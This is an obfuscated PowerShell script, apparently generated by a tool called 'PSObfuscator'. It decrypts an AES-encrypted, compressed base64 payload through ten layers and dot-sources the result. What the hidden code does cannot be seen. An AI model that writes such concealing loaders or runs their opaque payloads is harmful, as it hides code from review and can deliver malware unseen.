$__pso_5ff6f5cfa08a44e09c45a313ef95c0d0 = @{i=$MyInvocation;b=$PSBoundParameters;n=$input;v=$ExecutionContext.SessionState.PSVariable.GetValue('_');hv=($null -ne $ExecutionContext.SessionState.PSVariable.Get('_'));c=$ExecutionContext.SessionState.PSVariable.GetValue('PSCmdlet');hc=($null -ne $ExecutionContext.SessionState.PSVariable.Get('PSCmdlet'));a=$args;r=$PSScriptRoot;p=$PSCommandPath}
. (& {
param([string]$v271e4cf8efa64c10b0ceb2f009882c54,[int]$v59a2fe0f7c0846ee8183745f992280c9,[string]$vb7cc047b408447a9917893d6de8c1dfe)
$v9e76ad3888294ebea91b0801e00b3a42=[System.Convert]::FromBase64String($v271e4cf8efa64c10b0ceb2f009882c54)
for($vd13733857535457f8b90b6119ff3f959=0;$vd13733857535457f8b90b6119ff3f959 -lt $v59a2fe0f7c0846ee8183745f992280c9;$vd13733857535457f8b90b6119ff3f959++){
if($v9e76ad3888294ebea91b0801e00b3a42.Length -lt 128 -or (($v9e76ad3888294ebea91b0801e00b3a42.Length-112)%16) -ne 0){throw 'Invalid PSObfuscator payload.'}
$v2ffbf200341d4269a87f43f8bc0d8b79=[byte[]]::new(32)
$v299760f8474a45f6a498fa498d10867c=[byte[]]::new(32)
$v0c4937755fba4ff29da40f08bcfc6f55=[byte[]]::new(16)
$v3295e3f4363c4f159e2fab3cf184242b=[byte[]]::new(32)
$vec15f3263e0647498412a1c31ee6fde2=[byte[]]::new($v9e76ad3888294ebea91b0801e00b3a42.Length-112)
[System.Buffer]::BlockCopy($v9e76ad3888294ebea91b0801e00b3a42,0,$v2ffbf200341d4269a87f43f8bc0d8b79,0,32)
[System.Buffer]::BlockCopy($v9e76ad3888294ebea91b0801e00b3a42,32,$v299760f8474a45f6a498fa498d10867c,0,32)
[System.Buffer]::BlockCopy($v9e76ad3888294ebea91b0801e00b3a42,64,$v0c4937755fba4ff29da40f08bcfc6f55,0,16)
[System.Buffer]::BlockCopy($v9e76ad3888294ebea91b0801e00b3a42,80,$v3295e3f4363c4f159e2fab3cf184242b,0,32)
[System.Buffer]::BlockCopy($v9e76ad3888294ebea91b0801e00b3a42,112,$vec15f3263e0647498412a1c31ee6fde2,0,$vec15f3263e0647498412a1c31ee6fde2.Length)
$v452fed7fc92d449b8a1be66f6e714d47=[byte[]]::new(16+$vec15f3263e0647498412a1c31ee6fde2.Length)
[System.Buffer]::BlockCopy($v0c4937755fba4ff29da40f08bcfc6f55,0,$v452fed7fc92d449b8a1be66f6e714d47,0,16)
[System.Buffer]::BlockCopy($vec15f3263e0647498412a1c31ee6fde2,0,$v452fed7fc92d449b8a1be66f6e714d47,16,$vec15f3263e0647498412a1c31ee6fde2.Length)
$v66fb6f686afd4abfa968225b929bb0f0=[System.Security.Cryptography.HMACSHA256]::new($v299760f8474a45f6a498fa498d10867c)
try{$v73ca9ba0e9a046fdac4031ea298b33bf=$v66fb6f686afd4abfa968225b929bb0f0.ComputeHash($v452fed7fc92d449b8a1be66f6e714d47)}finally{$v66fb6f686afd4abfa968225b929bb0f0.Dispose()}
$vf5a7419806594942bc5bc6b634d726cc=0
for($ve7fbe8a5d2ac486cafe57f6ef9a6c1de=0;$ve7fbe8a5d2ac486cafe57f6ef9a6c1de -lt 32;$ve7fbe8a5d2ac486cafe57f6ef9a6c1de++){$vf5a7419806594942bc5bc6b634d726cc=$vf5a7419806594942bc5bc6b634d726cc -bor ($v3295e3f4363c4f159e2fab3cf184242b[$ve7fbe8a5d2ac486cafe57f6ef9a6c1de] -bxor $v73ca9ba0e9a046fdac4031ea298b33bf[$ve7fbe8a5d2ac486cafe57f6ef9a6c1de])}
if($vf5a7419806594942bc5bc6b634d726cc -ne 0){throw 'PSObfuscator payload integrity check failed.'}
$v86f193b21ff1419b8ad14f6bd8277757=[System.Security.Cryptography.Aes]::Create()
$vcc7b78f627804da3ac71c0bfeac2e479=$null
try{
$v86f193b21ff1419b8ad14f6bd8277757.KeySize=256
$v86f193b21ff1419b8ad14f6bd8277757.Mode=[System.Security.Cryptography.CipherMode]::CBC
$v86f193b21ff1419b8ad14f6bd8277757.Padding=[System.Security.Cryptography.PaddingMode]::PKCS7
$v86f193b21ff1419b8ad14f6bd8277757.Key=$v2ffbf200341d4269a87f43f8bc0d8b79
$v86f193b21ff1419b8ad14f6bd8277757.IV=$v0c4937755fba4ff29da40f08bcfc6f55
$vcc7b78f627804da3ac71c0bfeac2e479=$v86f193b21ff1419b8ad14f6bd8277757.CreateDecryptor()
$vf9eddab7cd3f48fb9e69f6c93c4bbcae=$vcc7b78f627804da3ac71c0bfeac2e479.TransformFinalBlock($vec15f3263e0647498412a1c31ee6fde2,0,$vec15f3263e0647498412a1c31ee6fde2.Length)
}finally{if($null -ne $vcc7b78f627804da3ac71c0bfeac2e479){$vcc7b78f627804da3ac71c0bfeac2e479.Dispose()};$v86f193b21ff1419b8ad14f6bd8277757.Dispose()}
if($vf9eddab7cd3f48fb9e69f6c93c4bbcae.Length -lt 2 -or $vf9eddab7cd3f48fb9e69f6c93c4bbcae[0] -gt 1){throw 'Invalid compression codec.'}
$vdf83b94932de40099c004e6436bed5db=[System.IO.MemoryStream]::new($vf9eddab7cd3f48fb9e69f6c93c4bbcae,1,$vf9eddab7cd3f48fb9e69f6c93c4bbcae.Length-1,$false)
$vf6066e040aa146d9a9fb7ea26c94cc0e=[System.IO.MemoryStream]::new()
$v4272ce4a0732420f88b2672885fa7fa4=if($vf9eddab7cd3f48fb9e69f6c93c4bbcae[0] -eq 0){[System.IO.Compression.GZipStream]::new($vdf83b94932de40099c004e6436bed5db,[System.IO.Compression.CompressionMode]::Decompress)}else{[System.IO.Compression.DeflateStream]::new($vdf83b94932de40099c004e6436bed5db,[System.IO.Compression.CompressionMode]::Decompress)}
try{
$vb06d0bdf0a9b4d079feabe8aa40c9c3d=[byte[]]::new(8192)
while(($v596d688b959f4a53970a38635e7ce553=$v4272ce4a0732420f88b2672885fa7fa4.Read($vb06d0bdf0a9b4d079feabe8aa40c9c3d,0,$vb06d0bdf0a9b4d079feabe8aa40c9c3d.Length)) -gt 0){
if(($vf6066e040aa146d9a9fb7ea26c94cc0e.Length+$v596d688b959f4a53970a38635e7ce553) -gt 67108864){throw 'PSObfuscator decoded block exceeds 64 MiB.'}
$vf6066e040aa146d9a9fb7ea26c94cc0e.Write($vb06d0bdf0a9b4d079feabe8aa40c9c3d,0,$v596d688b959f4a53970a38635e7ce553)
}
$v9e76ad3888294ebea91b0801e00b3a42=$vf6066e040aa146d9a9fb7ea26c94cc0e.ToArray()
}finally{$v4272ce4a0732420f88b2672885fa7fa4.Dispose();$vdf83b94932de40099c004e6436bed5db.Dispose();$vf6066e040aa146d9a9fb7ea26c94cc0e.Dispose()}
}
$vb9b17fc72a1d40faa663e2f60393f2c1=[System.Text.UTF8Encoding]::new($false,$true).GetString($v9e76ad3888294ebea91b0801e00b3a42)
$v7cb6916a124c4b0ab864d37ec4a598bf=$null
$v840ac6ad948b40b2a2cafca1633e8d68=$null
$v004785aba8a54d9fb880589f0dca8d1e=[System.Management.Automation.Language.Parser]::ParseInput($vb9b17fc72a1d40faa663e2f60393f2c1,$vb7cc047b408447a9917893d6de8c1dfe,[ref]$v7cb6916a124c4b0ab864d37ec4a598bf,[ref]$v840ac6ad948b40b2a2cafca1633e8d68)
if($v840ac6ad948b40b2a2cafca1633e8d68.Count -gt 0){throw ('Invalid decoded PowerShell: '+$v840ac6ad948b40b2a2cafca1633e8d68[0].Message)}
$v004785aba8a54d9fb880589f0dca8d1e.GetScriptBlock()
} ('{4}{5}{15}{0}{3}{12}{1}{14}{9}{2}{17}{20}{16}{18}{10}{6}{11}{19}{7}{13}{8}' -f @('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')) 10 $PSCommandPath)
